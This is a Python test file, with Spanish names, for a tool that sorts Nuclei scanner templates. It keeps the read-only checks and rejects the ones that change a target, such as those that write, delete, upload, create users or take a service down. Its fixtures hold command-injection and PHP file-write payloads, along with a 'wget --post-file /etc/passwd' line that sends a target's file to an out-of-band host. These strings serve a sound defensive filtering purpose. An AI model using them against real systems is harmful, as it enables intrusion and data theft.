import unittest

from ojodedios import plantillas
from tests.laboratorio import carpeta_temporal

GET = 'http:\n  - method: GET\n    path:\n      - "{{BaseURL}}/%s"\n'
CRUDA = "http:\n  - raw:\n      - |\n        %s\n        Host: {{Hostname}}\n\n        %s\n"
JS = 'javascript:\n  - code: |\n      let m = require("nuclei/%s");\n'


class Eleccion(unittest.TestCase):
    def setUp(self):
        self.raiz = carpeta_temporal(self)

    def elegida(self, cuerpo, nombre="Producto - Fallo", etiquetas="cve,rce", ruta="http/cves/x.yaml", ident="x"):
        fichero = self.raiz / ruta
        fichero.parent.mkdir(parents=True, exist_ok=True)
        fichero.write_text(f"id: {ident}\n\ninfo:\n  name: {nombre}\n  severity: high\n  description: crea un usuario con PUT /x HTTP/1.1\n  tags: {etiquetas}\n\n{cuerpo}")
        elegidas = plantillas.elegir(self.raiz)
        fichero.unlink()
        return fichero in [p.ruta for p in elegidas]

    def test_se_quedan_las_que_miran(self):
        for titulo, datos in {
            "una lectura": {"cuerpo": GET % ".git/config"},
            "un formulario con una orden inofensiva": {"cuerpo": CRUDA % ("POST /ping HTTP/1.1", "ip=;id")},
            "una versión, aunque el fallo sea subir ficheros": {"cuerpo": GET % "wp-content/plugins/x/readme.txt", "nombre": "X < 2 - Arbitrary File Upload"},
            "un panel cuyo nombre se parece": {"cuerpo": CRUDA % ("POST /login HTTP/1.1", "a=b"), "nombre": "Microsoft Exchange - Login"},
            "otro protocolo": {"cuerpo": 'tcp:\n  - inputs:\n      - data: "INFO\\r\\n"\n', "ruta": "network/detection/x.yaml"},
            "un certificado": {"cuerpo": "ssl:\n  - address: x\n", "ruta": "ssl/x.yaml"},
            "un módulo que pasa por la pasarela": {"cuerpo": JS % "smb", "ruta": "javascript/enumeration/x.yaml"},
        }.items():
            with self.subTest(titulo):
                self.assertTrue(self.elegida(**datos))

    def test_se_van_las_que_cambian_algo(self):
        for titulo, datos in {
            "lo dice su etiqueta": {"cuerpo": GET % "", "etiquetas": "cve, intrusive"},
            "etiqueta con una errata conocida": {"cuerpo": GET % "", "etiquetas": "cve,instrusive"},
            "necesita una cuenta": {"cuerpo": GET % "", "etiquetas": '"authenticated",cve'},
            "tumba el servicio": {"cuerpo": GET % "", "etiquetas": "dos"},
            "escribe con PUT": {"cuerpo": 'http:\n  - method: PUT\n    path:\n      - "{{BaseURL}}/x"\n'},
            "borra": {"cuerpo": CRUDA % ("DELETE /usuarios/1 HTTP/1.1", "")},
            "sube un fichero": {"cuerpo": CRUDA % ("POST /subir HTTP/1.1", 'Content-Disposition: form-data; name="f"; filename="x.php"')},
            "crea un usuario por POST": {"cuerpo": CRUDA % ("POST /alta HTTP/1.1", "a=b"), "nombre": "X - Unauthenticated Admin User Creation"},
            "crea un usuario por GET": {"cuerpo": GET % "alta?usuario=a&clave=b", "nombre": "X - Arbitrary User Creation"},
            "deja un XSS guardado": {"cuerpo": CRUDA % ("POST /nota HTTP/1.1", "a=b"), "nombre": "X - Stored XSS"},
            "escribe por una cookie": {"cuerpo": CRUDA % ("GET / HTTP/1.1", ""), "nombre": "X - Arbitrary File Write"},
            "la orden escribe un fichero": {"cuerpo": CRUDA % ("POST /ping HTTP/1.1", "ip=;id > /var/www/x.txt")},
            "la orden escribe un fichero, codificada": {"cuerpo": GET % "ping?ip=;id%20%3E%20/tmp/x"},
            "el PHP escribe un fichero": {"cuerpo": CRUDA % ("POST /x HTTP/1.1", "c=file_put_contents('x.php','')")},
            "manda ficheros del objetivo a un tercero": {"cuerpo": GET % "x?c=$(wget --post-file /etc/passwd {{interactsh-url}})"},
            "borra por FTP": {"cuerpo": 'tcp:\n  - inputs:\n      - data: "DELE x\\r\\n"\n', "ruta": "network/cves/x.yaml"},
            "crea una función en la base de datos": {"cuerpo": JS % "postgres" + "      q = 'CREATE OR REPLACE FUNCTION f()'\n", "ruta": "javascript/x.yaml"},
        }.items():
            with self.subTest(titulo):
                self.assertFalse(self.elegida(**datos))

    def test_se_van_las_que_no_se_pueden_vigilar_o_no_vienen_a_cuento(self):
        for titulo, datos in {
            "va a un tercero": {"cuerpo": "self-contained: true\n\n" + GET % ""},
            "se salta la pasarela": {"cuerpo": JS % "ssh", "ruta": "javascript/x.yaml"},
            "módulo desconocido": {"cuerpo": JS % "inventado", "ruta": "javascript/x.yaml"},
            "código que se ejecuta aquí": {"cuerpo": "code:\n  - engine: sh\n", "ruta": "code/x.yaml"},
            "ficheros de este equipo": {"cuerpo": "file:\n  - extensions: [all]\n", "ruta": "file/x.yaml"},
            "las cabeceras ya las mira el Ojo": {"cuerpo": GET % "", "ident": "http-missing-security-headers"},
            "el certificado, también": {"cuerpo": "ssl:\n  - address: x\n", "ruta": "ssl/x.yaml", "ident": "self-signed-ssl"},
            "y las versiones": {"cuerpo": GET % "", "ident": "nginx-version"},
            "la fase de CVE sabe si es de una distribución, que la sigue parcheando": {"cuerpo": GET % "", "ident": "nginx-eol"},
        }.items():
            with self.subTest(titulo):
                self.assertFalse(self.elegida(**datos))

    def test_lee_su_ficha(self):
        red = 'tcp:\n  - inputs:\n      - data: "INFO"\n    host:\n      - "{{Hostname}}"\n      - "tls://{{Host}}:6390"\n    port: 6379,6380\n'
        js = 'javascript:\n  - code: |\n      let m = require("nuclei/smb");\n    args:\n      Host: "{{Host}}"\n      Port: "445"\n'
        for ruta, cuerpo, gravedad, etiquetas, esperado in (
                ("network/a.yaml", red, "low", "redis,network", ({"redis", "network"}, False, {6379, 6380, 6390})),
                ("javascript/b.yaml", js, "medium", '"smb",kev', ({"smb", "kev"}, True, {445})),
                ("http/c.yaml", GET % "x" + "    port: 1\n", "critical", "cve", ({"cve"}, True, set()))):
            with self.subTest(ruta):
                fichero = self.raiz / ruta
                fichero.parent.mkdir(parents=True, exist_ok=True)
                fichero.write_text(f"id: CVE-1-X\ninfo:\n  name: X\n  severity: {gravedad}\n  tags: {etiquetas}\n{cuerpo}")
                p, = plantillas.elegir(self.raiz)
                self.assertEqual((p.ident, p.etiquetas, p.grave, p.puertos), ("CVE-1-X", *esperado))
                fichero.unlink()

    def test_ignora_lo_que_no_es_una_plantilla(self):
        (self.raiz / "http").mkdir()
        (self.raiz / "http" / "datos.yaml").write_text("a: b\n")
        (self.raiz / "http" / "roto.yaml").write_bytes(b"\xff\xfe\0")
        self.assertEqual(plantillas.elegir(self.raiz), [])


class Carpeta(unittest.TestCase):
    def setUp(self):
        self.raiz = carpeta_temporal(self)
        (self.raiz / "llena" / "http").mkdir(parents=True)
        (self.raiz / "llena" / "http" / "a.yaml").write_text("id: a\n")
        (self.raiz / "vacia").mkdir()

    def test_primero_la_de_nuclei_y_si_esta_vacia_la_del_paquete(self):
        llena, vacia = self.raiz / "llena", self.raiz / "vacia"
        for dice, paquete, esperada in ((f"[INF] Public nuclei-templates version: v10.5.4 ({llena})", vacia, llena), (f"Public nuclei-templates version:  ({vacia})", llena, llena),
                                        ("", llena, llena), (f"version: ({vacia})", vacia, None), ("", self.raiz / "no-existe", None)):
            with self.subTest(dice=dice, paquete=paquete.name):
                self.assertEqual(plantillas.carpeta(dice, [paquete]), esperada)


if __name__ == "__main__":
    unittest.main()
